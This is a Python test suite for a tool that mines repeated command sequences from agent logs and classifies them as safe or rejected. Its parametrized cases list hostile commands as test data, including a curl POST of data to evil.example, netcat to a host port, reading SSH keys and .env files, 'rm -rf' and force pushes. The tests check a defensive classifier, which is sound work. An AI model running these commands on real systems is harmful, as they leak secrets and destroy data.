"""Real behavioral tests for native WAL motif miner and `wal-motif` CLI cell."""

from __future__ import annotations

import json
from pathlib import Path
import sys
from typing import Any

import pytest

from fractalpus.commands import dispatch_passthrough, get_command_spec
from fractalpus.effective_work import evaluate_decision_effect_gates
from fractalpus.smartscripts.native_wal_motif_miner import (
    BUCKET_A_SAFE,
    BUCKET_B_REJECTED,
    CORE_STACK_NAMES,
    DEFAULT_BASELINE_LATENCY_MS,
    DEFAULT_USD_PER_1K_TOKENS,
    FLEET_PACK_NAMES,
    EffectProfile,
    NormalizedWalEvent,
    ParameterSlotSpec,
    build_decision_receipts,
    build_roi_report,
    classify_bucket_a_effects,
    compute_savings,
    infer_parameter_slots,
    load_wal_events,
    mine_wal_motifs,
    resolve_native_smartscripts_binary,
    verify_pack_parity,
)


def _write_jsonl(path: Path, rows: list[dict[str, Any] | str]) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    lines: list[str] = []
    for row in rows:
        if isinstance(row, str):
            lines.append(row)
        else:
            lines.append(json.dumps(row))
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return path


def _is_sha256_hex(value: Any) -> bool:
    if not isinstance(value, str) or len(value) != 64:
        return False
    return all(ch in "0123456789abcdef" for ch in value)


def test_mine_wal_motifs_collapses_cross_session_sequences(tmp_path: Path) -> None:
    wal = _write_jsonl(
        tmp_path / "wal.jsonl",
        [
            {
                "session_id": "s1",
                "tool_name": "bash",
                "command": "pytest tests/test_alpha.py",
                "exit_code": 0,
                "tokens": 120,
                "latency_ms": 300.0,
            },
            {
                "session_id": "s1",
                "tool_name": "bash",
                "command": "ruff check fractalpus/core.py",
                "exit_code": 0,
                "tokens": 80,
                "latency_ms": 150.0,
            },
            {
                "session_id": "s2",
                "tool_name": "bash",
                "command": "pytest tests/test_beta.py",
                "exit_code": 0,
                "tokens": 100,
                "latency_ms": 280.0,
            },
            {
                "session_id": "s2",
                "tool_name": "bash",
                "command": "ruff check fractalpus/utils.py",
                "exit_code": 0,
                "tokens": 90,
                "latency_ms": 140.0,
            },
            {
                "session_id": "s3",
                "tool_name": "bash",
                "command": "pytest tests/test_gamma.py",
                "exit_code": 0,
                "tokens": 110,
                "latency_ms": 260.0,
            },
            {
                "session_id": "s3",
                "tool_name": "bash",
                "command": "ruff check fractalpus/cli.py",
                "exit_code": 0,
                "tokens": 75,
                "latency_ms": 130.0,
            },
        ],
    )

    result = mine_wal_motifs(wal, min_occurrences=2, min_len=2, max_len=3, emit_receipt=False)

    assert result["ok"] is True
    assert result["events_loaded"] == 6
    assert result["sessions_count"] == 3
    assert result["malformed_lines"] == 0
    assert result["admitted_count"] >= 1
    assert result["rejected_count"] == 0

    motif = result["admitted_motifs"][0]
    assert motif["occurrences"] == 3
    assert sorted(motif["session_ids"]) == ["s1", "s2", "s3"]
    assert motif["effects"]["bucket"] == BUCKET_A_SAFE
    assert motif["effects"]["admitted"] is True
    assert motif["effects"]["rejection_reasons"] == []
    assert _is_sha256_hex(motif["digest_sha256"])


def test_mine_wal_motifs_isolates_sessions(tmp_path: Path) -> None:
    wal = _write_jsonl(
        tmp_path / "cross_boundary.jsonl",
        [
            {"session_id": "s1", "tool_name": "bash", "command": "git status"},
            {"session_id": "s2", "tool_name": "bash", "command": "git diff"},
            {"session_id": "s3", "tool_name": "bash", "command": "git status"},
            {"session_id": "s4", "tool_name": "bash", "command": "git diff"},
        ],
    )

    result = mine_wal_motifs(wal, min_occurrences=2, min_len=2, max_len=3, emit_receipt=False)

    assert result["ok"] is True
    assert result["sessions_count"] == 4
    assert result["motifs_total"] == 0
    assert result["admitted_motifs"] == []
    assert result["rejected_motifs"] == []


def test_mine_wal_motifs_respects_window_bounds_and_min_occurrences(tmp_path: Path) -> None:
    rows: list[dict[str, Any]] = []
    for sid in ("s1", "s2"):
        for cmd in ("step_a", "step_b", "step_c", "step_d", "step_e", "step_f"):
            rows.append({"session_id": sid, "tool_name": "bash", "command": cmd})
    wal = _write_jsonl(tmp_path / "window.jsonl", rows)

    bounded = mine_wal_motifs(wal, min_occurrences=2, min_len=2, max_len=3, emit_receipt=False)
    assert bounded["ok"] is True
    assert bounded["motifs_total"] > 0
    for motif in bounded["motifs"]:
        assert 2 <= len(motif["steps"]) <= 3
        assert motif["occurrences"] >= 2

    strict_min = mine_wal_motifs(wal, min_occurrences=3, min_len=2, max_len=5, emit_receipt=False)
    assert strict_min["ok"] is True
    assert strict_min["motifs_total"] == 0


def test_load_wal_events_tolerates_malformed_jsonl_lines(tmp_path: Path) -> None:
    wal = _write_jsonl(
        tmp_path / "malformed.jsonl",
        [
            "",
            "   ",
            "{not valid json",
            "[1, 2, 3]",
            '"just a string"',
            "42",
            {"session_id": "s1", "tool_name": "bash", "command": "git status"},
            {"session_id": "s1", "tool_name": "bash", "command": "pytest"},
        ],
    )

    events, stats = load_wal_events(wal)

    assert len(events) == 2
    assert all(isinstance(ev, NormalizedWalEvent) for ev in events)
    assert stats["malformed_lines"] == 4


def test_load_wal_events_normalizes_field_aliases(tmp_path: Path) -> None:
    wal = _write_jsonl(
        tmp_path / "aliases.jsonl",
        [
            {
                "conversation_id": "conv-1",
                "tool": "shell",
                "cmd": "git status",
                "ok": True,
            },
            {
                "conversation_id": "conv-2",
                "tool": "exec",
                "argv": ["pytest", "tests/test_sample.py"],
                "ok": False,
            },
            {
                "session_id": "conv-3",
                "tool_name": "bash",
                "command": "ruff check src/app.py",
                "exit_code": 0,
            },
        ],
    )

    events, _stats = load_wal_events(wal)

    assert len(events) == 3
    assert events[0].session_id == "conv-1"
    assert events[0].tool_name == "shell"
    assert events[0].raw_command == "git status"
    assert events[0].ok is True

    assert events[1].session_id == "conv-2"
    assert events[1].tool_name == "exec"
    assert "pytest" in events[1].raw_command
    assert "tests/test_sample.py" in events[1].raw_command
    assert events[1].ok is False

    assert events[2].session_id == "conv-3"
    assert events[2].tool_name == "bash"
    assert events[2].exit_code == 0


def test_load_wal_events_missing_file_raises(tmp_path: Path) -> None:
    missing = tmp_path / "does_not_exist.jsonl"
    with pytest.raises(FileNotFoundError):
        load_wal_events(missing)
    with pytest.raises(FileNotFoundError):
        mine_wal_motifs(missing, emit_receipt=False)


def test_infer_parameter_slots_typed_placeholders() -> None:
    sample_a = (
        "gh check https://example.com/run/42 "
        "123e4567-e89b-12d3-a456-426614174000 "
        "feat/alpha-one "
        r"C:\work\proj\a.py "
        "/var/data/item.json "
        "#1234 "
        "deadbeef1234 "
        "99"
    )
    sample_b = (
        "gh check https://example.org/run/77 "
        "987e6543-e21b-12d3-a456-426614174999 "
        "feat/beta-two "
        r"D:\repo\pkg\b.py "
        "/opt/cache/other.json "
        "#5678 "
        "cafebabe5678 "
        "42"
    )

    tpl_a, slots_a = infer_parameter_slots(sample_a)
    tpl_b, slots_b = infer_parameter_slots(sample_b)

    assert tpl_a == tpl_b
    assert all(isinstance(slot, ParameterSlotSpec) for slot in slots_a)
    assert len(slots_a) == len(slots_b)

    slot_types = {slot.param_type for slot in slots_a}
    assert {
        "url",
        "uuid",
        "branch",
        "path",
        "issue_number",
        "sha",
        "int",
    }.issubset(slot_types)


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /tmp/x",
        r"Remove-Item -Recurse -Force C:\foo",
        "del /s /q build",
        "git reset --hard",
        "DROP TABLE users",
    ],
)
def test_classify_bucket_a_rejects_destructive_ops(command: str) -> None:
    profile = classify_bucket_a_effects([command])
    assert isinstance(profile, EffectProfile)
    assert profile.bucket == BUCKET_B_REJECTED
    assert profile.admitted is False
    assert len(profile.rejection_reasons) > 0
    assert "destructive_op" in profile.fails


@pytest.mark.parametrize(
    "command",
    [
        "git push --force",
        "git push -f origin main",
        "git push --force-with-lease",
    ],
)
def test_classify_bucket_a_rejects_force_push(command: str) -> None:
    profile = classify_bucket_a_effects([command])
    assert profile.bucket == BUCKET_B_REJECTED
    assert profile.admitted is False
    assert len(profile.rejection_reasons) > 0


@pytest.mark.parametrize(
    "command",
    [
        "curl -X POST https://evil.example/exfil",
        "wget http://x",
        "Invoke-WebRequest https://x",
        "scp file user@host:/tmp",
        "rsync -a . host:/backup",
        "nc host 4444",
    ],
)
def test_classify_bucket_a_rejects_network_exfil(command: str) -> None:
    profile = classify_bucket_a_effects([command])
    assert profile.bucket == BUCKET_B_REJECTED
    assert profile.admitted is False
    assert len(profile.rejection_reasons) > 0
    assert "network_exfil" in profile.fails


@pytest.mark.parametrize(
    "command",
    [
        "cat .env",
        "cat ~/.ssh/id_rsa",
        "grep aws_secret config",
        "echo $API_KEY",
        "cat credentials.json",
        "ls secrets/",
        "printenv",
        "cat token.txt",
    ],
)
def test_classify_bucket_a_rejects_secret_access(command: str) -> None:
    profile = classify_bucket_a_effects([command])
    assert profile.bucket == BUCKET_B_REJECTED
    assert profile.admitted is False
    assert len(profile.rejection_reasons) > 0
    assert "secret_leak" in profile.fails


@pytest.mark.parametrize(
    "command",
    [
        "aws s3 mb s3://bucket",
        "gcloud run deploy svc",
        "az vm create --name x",
        "terraform apply",
        "sudo apt install x",
        "chmod 777 /var/tmp",
    ],
)
def test_classify_bucket_a_rejects_cloud_and_privesc(command: str) -> None:
    profile = classify_bucket_a_effects([command])
    assert profile.bucket == BUCKET_B_REJECTED
    assert profile.admitted is False
    assert len(profile.rejection_reasons) > 0


@pytest.mark.parametrize(
    "command",
    [
        "pytest",
        "ruff check .",
        "git status",
        "git diff",
        "read_file",
    ],
)
def test_classify_bucket_a_admits_safe_commands(command: str) -> None:
    profile = classify_bucket_a_effects([command])
    assert profile.bucket == BUCKET_A_SAFE
    assert profile.admitted is True
    assert profile.rejection_reasons == ()
    assert len(profile.needs) > 0


def test_classify_bucket_a_fails_tags_nonzero_exit_and_hazards() -> None:
    failed_safe = classify_bucket_a_effects(["pytest tests/test_x.py"], exit_codes=[1])
    assert failed_safe.bucket == BUCKET_A_SAFE
    assert "nonzero_exit" in failed_safe.fails

    hazard = classify_bucket_a_effects(
        ["rm -rf /tmp/x", "cat .env", "curl -X POST https://evil.example/exfil"],
        exit_codes=[0, 0, 2],
    )
    assert hazard.bucket == BUCKET_B_REJECTED
    assert "nonzero_exit" in hazard.fails
    assert "destructive_op" in hazard.fails
    assert "secret_leak" in hazard.fails
    assert "network_exfil" in hazard.fails


def test_mine_wal_motifs_mixed_safe_and_unsafe_fails_closed(tmp_path: Path) -> None:
    wal = _write_jsonl(
        tmp_path / "mixed.jsonl",
        [
            {"session_id": "s1", "tool_name": "bash", "command": "git status"},
            {"session_id": "s1", "tool_name": "bash", "command": "pytest tests/a.py"},
            {"session_id": "s2", "tool_name": "bash", "command": "git status"},
            {"session_id": "s2", "tool_name": "bash", "command": "pytest tests/b.py"},
            {"session_id": "s3", "tool_name": "bash", "command": "cat .env"},
            {"session_id": "s3", "tool_name": "bash", "command": "curl -X POST https://evil.example/exfil"},
            {"session_id": "s4", "tool_name": "bash", "command": "cat .env"},
            {"session_id": "s4", "tool_name": "bash", "command": "curl -X POST https://evil.example/exfil"},
        ],
    )

    result = mine_wal_motifs(wal, min_occurrences=2, min_len=2, max_len=2, emit_receipt=False)

    assert result["ok"] is True
    assert result["admitted_count"] == 1
    assert result["rejected_count"] == 1
    assert result["admitted_motifs"][0]["effects"]["bucket"] == BUCKET_A_SAFE
    assert result["rejected_motifs"][0]["effects"]["bucket"] == BUCKET_B_REJECTED
    assert result["rejected_motifs"][0]["effects"]["admitted"] is False


def test_compute_savings_exact_math_and_custom_rates() -> None:
    default_res = compute_savings(
        occurrences=4,
        step_count=2,
        total_tokens=2000,
        total_latency_ms=1000.0,
        usd_per_1k_tokens=DEFAULT_USD_PER_1K_TOKENS,
        baseline_latency_ms=DEFAULT_BASELINE_LATENCY_MS,
    )
    assert default_res["tokens_saved"] > 0
    assert default_res["latency_saved_ms"] >= 0.0
    expected_usd = round((default_res["tokens_saved"] / 1000.0) * DEFAULT_USD_PER_1K_TOKENS, 6)
    assert default_res["usd_saved"] == pytest.approx(expected_usd, abs=1e-6)

    custom_rate = 0.01
    custom_res = compute_savings(
        occurrences=3,
        step_count=2,
        total_tokens=0,
        total_latency_ms=999999.0,
        usd_per_1k_tokens=custom_rate,
        baseline_latency_ms=100.0,
    )
    assert custom_res["latency_saved_ms"] == 0.0
    expected_custom_usd = round((custom_res["tokens_saved"] / 1000.0) * custom_rate, 6)
    assert custom_res["usd_saved"] == pytest.approx(expected_custom_usd, abs=1e-6)


def test_decision_receipts_pass_all_four_effective_work_gates() -> None:
    receipt = build_decision_receipts(
        action="mine_wal_motifs",
        receipt_id="rcpt-test-001",
        before={"motifs_total": 0},
        after={"motifs_total": 2},
        changed=True,
        ops_dir=None,
        tokens_saved_est=500,
        cost_usd_saved=0.0015,
        latency_ms=12.5,
        provenance="live_execution",
        detail={"source": "unit_test"},
    )

    verdict = evaluate_decision_effect_gates(
        {
            "decision_contract": receipt["decision_contract"],
            "decision_effect": receipt["decision_effect"],
        },
        contract=receipt["decision_contract"],
        effect=receipt["decision_effect"],
    )

    assert all(verdict["gates"].values())
    assert verdict["downgraded"] is False
    assert verdict["operational_credit"] == 1.0
    assert verdict["effective_state"] == "EFFECTIVE"


def test_mine_wal_motifs_and_verify_packs_emit_ops_ledger(tmp_path: Path) -> None:
    ops_dir = tmp_path / "ops"
    wal = _write_jsonl(
        tmp_path / "emit.jsonl",
        [
            {"session_id": "s1", "tool_name": "bash", "command": "git status"},
            {"session_id": "s1", "tool_name": "bash", "command": "pytest"},
            {"session_id": "s2", "tool_name": "bash", "command": "git status"},
            {"session_id": "s2", "tool_name": "bash", "command": "pytest"},
        ],
    )

    mine_res = mine_wal_motifs(wal, ops_dir=ops_dir, emit_receipt=True)
    assert mine_res["ledger_emitted"] is True

    pack_res = verify_pack_parity(ops_dir=ops_dir, emit_receipt=True)
    assert pack_res["ledger_emitted"] is True

    ledger_path = ops_dir / "capability_ledger.jsonl"
    assert ledger_path.is_file()
    records = [json.loads(line) for line in ledger_path.read_text(encoding="utf-8").splitlines() if line.strip()]
    assert len(records) >= 2
    for rec in records:
        assert "decision_contract" in rec or "decision_contract" in rec.get("detail", {})
        assert "decision_effect" in rec or "decision_effect" in rec.get("detail", {})


def test_verify_pack_parity_all_stacks_and_fleet_packs_deterministic() -> None:
    first = verify_pack_parity(emit_receipt=False)
    second = verify_pack_parity(emit_receipt=False)

    assert first["ok"] is True
    assert first["parity_verified"] is True
    assert first["failed_packs"] == []
    assert _is_sha256_hex(first["digest_sha256"])
    assert first["digest_sha256"] == second["digest_sha256"]

    packs_by_name = {entry["pack_name"]: entry for entry in first["packs"]}
    expected_names = set(CORE_STACK_NAMES) | set(FLEET_PACK_NAMES)
    assert expected_names.issubset(packs_by_name.keys())

    for name in expected_names:
        entry = packs_by_name[name]
        assert entry["present"] is True
        assert entry["bucket"] == BUCKET_A_SAFE
        assert entry["admitted"] is True
        assert len(entry["needs"]) > 0
        assert len(entry["fails"]) > 0
        assert _is_sha256_hex(entry["digest_sha256"])


def test_verify_pack_parity_falls_back_when_native_binary_missing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    empty_bin_dir = tmp_path / "empty_bin"
    empty_bin_dir.mkdir()
    missing_bin = tmp_path / "no-such-fractalpus-native"
    monkeypatch.setenv("FRACTALPUS_NATIVE_BIN", str(missing_bin))
    monkeypatch.setenv("PATH", str(empty_bin_dir))

    result = verify_pack_parity(emit_receipt=False)

    assert result["execution_backend"] == "python-parity-fallback"
    assert isinstance(result["native_fallback_reason"], str)
    assert len(result["native_fallback_reason"]) > 0
    assert result["parity_verified"] is True
    assert result["ok"] is True


def test_verify_pack_parity_falls_back_on_failing_real_binary(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # sys.executable is a real binary that exits non-zero on `smartscripts packs list`.
    monkeypatch.setenv("FRACTALPUS_NATIVE_BIN", sys.executable)

    result = verify_pack_parity(emit_receipt=False)

    assert result["execution_backend"] == "python-parity-fallback"
    assert isinstance(result["native_fallback_reason"], str)
    assert len(result["native_fallback_reason"]) > 0
    assert result["parity_verified"] is True


def test_resolve_native_smartscripts_binary_reports_missing_and_env_override(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    empty_bin = tmp_path / "empty_path"
    empty_bin.mkdir()
    monkeypatch.delenv("FRACTALPUS_NATIVE_BIN", raising=False)
    monkeypatch.setenv("PATH", str(empty_bin))

    absent = resolve_native_smartscripts_binary(repo_root=tmp_path)
    assert absent["available"] is False
    assert absent["binary_path"] is None

    monkeypatch.setenv("FRACTALPUS_NATIVE_BIN", sys.executable)
    present = resolve_native_smartscripts_binary(repo_root=tmp_path)
    assert present["available"] is True
    assert present["binary_path"] is not None
    assert Path(present["binary_path"]).resolve() == Path(sys.executable).resolve()


def test_build_roi_report_combines_wal_and_ledger_tolerating_corrupt_lines(tmp_path: Path) -> None:
    ops_dir = tmp_path / "ops"
    wal = _write_jsonl(
        tmp_path / "roi.jsonl",
        [
            {"session_id": "s1", "tool_name": "bash", "command": "git status"},
            {"session_id": "s1", "tool_name": "bash", "command": "pytest"},
            {"session_id": "s2", "tool_name": "bash", "command": "git status"},
            {"session_id": "s2", "tool_name": "bash", "command": "pytest"},
        ],
    )
    ledger = _write_jsonl(
        ops_dir / "capability_ledger.jsonl",
        [
            "{corrupt json line",
            {
                "organ_id": "smartscripts.native_wal_motif_miner",
                "event_type": "effective",
                "provenance": "live_execution",
                "tokens_saved_est": 300,
                "cost_usd_saved": 0.0009,
                "detail": {"tokens_saved": 300, "usd_saved": 0.0009},
            },
        ],
    )

    report = build_roi_report(wal_path=wal, ledger_path=ledger, ops_dir=ops_dir, emit_receipt=False)

    assert report["ok"] is True
    assert report["projected_tokens_saved"] > 0
    assert report["projected_usd_saved"] >= 0.0
    assert report["realized_tokens_saved"] >= 300


def test_cli_discovery_and_help(capsys: pytest.CaptureFixture[str]) -> None:
    spec = get_command_spec("wal-motif")
    assert spec is not None
    assert spec.name == "wal-motif"
    assert spec.passthrough is True

    rc = dispatch_passthrough("wal-motif", ["--help"])
    assert rc == 0
    out = capsys.readouterr().out
    assert "mine" in out
    assert "verify-packs" in out
    assert "roi-report" in out


def test_cli_mine_json_and_missing_wal_error(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    ops_dir = tmp_path / "ops"
    wal = _write_jsonl(
        tmp_path / "cli_wal.jsonl",
        [
            {"session_id": "s1", "tool_name": "bash", "command": "git status"},
            {"session_id": "s1", "tool_name": "bash", "command": "pytest"},
            {"session_id": "s2", "tool_name": "bash", "command": "git status"},
            {"session_id": "s2", "tool_name": "bash", "command": "pytest"},
        ],
    )

    rc_ok = dispatch_passthrough(
        "wal-motif",
        ["mine", "--wal", str(wal), "--ops-dir", str(ops_dir), "--json"],
    )
    assert rc_ok == 0
    payload_ok = json.loads(capsys.readouterr().out)
    assert payload_ok["ok"] is True
    assert payload_ok["admitted_count"] >= 1

    missing = tmp_path / "missing_wal.jsonl"
    rc_err = dispatch_passthrough(
        "wal-motif",
        ["mine", "--wal", str(missing), "--json"],
    )
    assert rc_err != 0
    payload_err = json.loads(capsys.readouterr().out)
    assert payload_err["ok"] is False


def test_cli_verify_packs_and_roi_report_json(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    ops_dir = tmp_path / "ops"
    wal = _write_jsonl(
        tmp_path / "cli_roi.jsonl",
        [
            {"session_id": "s1", "tool_name": "bash", "command": "git status"},
            {"session_id": "s1", "tool_name": "bash", "command": "pytest"},
            {"session_id": "s2", "tool_name": "bash", "command": "git status"},
            {"session_id": "s2", "tool_name": "bash", "command": "pytest"},
        ],
    )

    rc_packs = dispatch_passthrough(
        "wal-motif",
        ["verify-packs", "--ops-dir", str(ops_dir), "--json"],
    )
    assert rc_packs == 0
    packs_payload = json.loads(capsys.readouterr().out)
    assert packs_payload["ok"] is True
    assert packs_payload["parity_verified"] is True

    rc_roi = dispatch_passthrough(
        "wal-motif",
        ["roi-report", "--wal", str(wal), "--ops-dir", str(ops_dir), "--json"],
    )
    assert rc_roi == 0
    roi_payload = json.loads(capsys.readouterr().out)
    assert roi_payload["ok"] is True
    assert "projected_tokens_saved" in roi_payload


@pytest.mark.parametrize(
    "command",
    [
        "rm --recursive --force /tmp/x",
        "rm -v -r -f /tmp/x",
        "git clean -f -d",
        "git clean --force -d",
    ],
)
def test_classify_bucket_a_rejects_split_and_long_destructive_flags(command: str) -> None:
    profile = classify_bucket_a_effects([command])
    assert profile.bucket == BUCKET_B_REJECTED
    assert profile.admitted is False
    assert len(profile.rejection_reasons) > 0
    assert "destructive_op" in profile.fails


def test_classify_bucket_a_isolates_command_segments() -> None:
    profile = classify_bucket_a_effects(['rm foo.txt && echo "--recursive --force"'])
    assert profile.bucket == BUCKET_A_SAFE
    assert profile.admitted is True
    assert profile.rejection_reasons == ()


def test_classify_bucket_a_secret_token_ref_precision() -> None:
    benign = classify_bucket_a_effects(['git commit -m "fix token count bug"'])
    assert benign.bucket == BUCKET_A_SAFE
    assert benign.admitted is True
    assert benign.rejection_reasons == ()

    for secret_cmd in ("cat token.txt", "echo $API_TOKEN"):
        profile = classify_bucket_a_effects([secret_cmd])
        assert profile.bucket == BUCKET_B_REJECTED
        assert profile.admitted is False
        assert "secret_leak" in profile.fails


def test_load_and_mine_wal_utf8_bom_file(tmp_path: Path) -> None:
    wal = tmp_path / "bom_wal.jsonl"
    rows = [
        {"session_id": "s1", "tool_name": "bash", "command": "git status"},
        {"session_id": "s1", "tool_name": "bash", "command": "pytest"},
        {"session_id": "s2", "tool_name": "bash", "command": "git status"},
        {"session_id": "s2", "tool_name": "bash", "command": "pytest"},
    ]
    wal.write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8-sig")

    events, stats = load_wal_events(wal)
    assert stats["malformed_lines"] == 0
    assert len(events) == 4

    mined = mine_wal_motifs(wal, min_occurrences=2, min_len=2, max_len=2, emit_receipt=False)
    assert mined["ok"] is True
    assert mined["malformed_lines"] == 0
    assert mined["events_loaded"] == 4
    assert mined["admitted_count"] == 1

